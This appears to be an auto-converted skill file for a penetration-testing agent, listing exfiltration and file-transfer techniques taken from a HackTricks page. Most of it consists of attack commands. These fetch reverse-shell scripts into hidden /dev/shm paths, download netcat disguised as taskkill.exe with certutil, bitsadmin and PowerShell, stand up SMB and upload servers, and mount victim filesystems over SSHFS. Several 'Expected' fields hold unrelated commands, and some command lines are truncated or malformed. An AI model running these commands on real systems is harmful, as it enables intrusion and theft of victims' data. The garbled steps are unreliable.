---
id: challenge-exfiltration-214f24
name: Exfiltration
description: Check https://lots-project.com/ to find commonly whitelisted domains that can be abused
category: misc
triggers: [exfiltration, encoding, unknown]
tools: [curl, wget, netcat, python, file, openssl]
artifacts: [.pdf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-8fe78b51e2b8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Exfiltration

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8fe78b51e2b8.json` (`TECH-6742048371982C8C`)
**Source validation:** `imported`

## When to use

- Exfiltration
- encoding
- Unknown

## Steps

### 1. Copy\&Paste Base64

Linux Windows

```bash
base64 -w0  #Encode file
base64 -d file #Decode file
```

**Expected:** certutil -encode payload.dll payload.b64 certutil -decode payload.b64 payload.dll

### 2. HTTP

Linux Windows

```bash
wget {target_ip}:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget {target_ip}:8000/tcp_pty_backconnect.py -P /dev/shm
curl {target_ip}:8000/shell.py -o /dev/shm/shell.py
fetch {target_ip}:8000/shell.py #FreeBSD
```

### 3. HTTP (command 2)

Linux Windows

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://{target_ip}:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://{target_ip}:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://{target_ip}/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### 4. Upload files

SimpleHttpServerWithFileUploads SimpleHttpServer printing GET and POSTs (also headers) Python module uploadserver:

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### 5. SMB

Kali as server Or create a smb share using samba: Windows

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

**Expected:** apt-get install samba mkdir /tmp/smb chmod 777 /tmp/smb #Add to the end of /etc/samba/smb.conf this: [public] comment = Samba on Ubuntu path = /tmp/smb read only = no browsable = yes guest ok = Yes #Start samba service smbd restart

### 6. SMB (command 2)

Kali as server Or create a smb share using samba: Windows

```bash
CMD-Wind> \\{target_ip}\path\to\exe
CMD-Wind> net use z: \\{target_ip}\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\{target_ip}\kali"
WindPS-2> cd new_disk:
```

**Expected:** apt-get install samba mkdir /tmp/smb chmod 777 /tmp/smb #Add to the end of /etc/samba/smb.conf this: [public] comment = Samba on Ubuntu path = /tmp/smb read only = no browsable = yes guest ok = Yes #Start samba service smbd restart

### 7. SCP

The attacker has to have SSHd running.

```bash
scp @:/
```

### 8. SSHFS

If the victim has SSH, the attacker can mount a directory from the victim to the attacker.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions @:/ /mnt/sshfs/
```

### 9. Upload file to victim

thanks to @BinaryShadow\_

```bash
nc -w5 -lvnp 80  file.txt
```

### 10. **SMTP**

If you can send data to an SMTP server, you can create an SMTP to receive the data with python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### 11. TFTP

By default in XP and 2003 (in others it needs to be explicitly added during installation) In Kali, start TFTP server: TFTP server in python: In victim, connect to the Kali server:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

### 12. TFTP (command 2)

By default in XP and 2003 (in others it needs to be explicitly added during installation) In Kali, start TFTP server: TFTP server in python: In victim, connect to the Kali server:

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p
```

## Placeholders to review

`POST`, `HOST`, `CMD`, `SMB`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
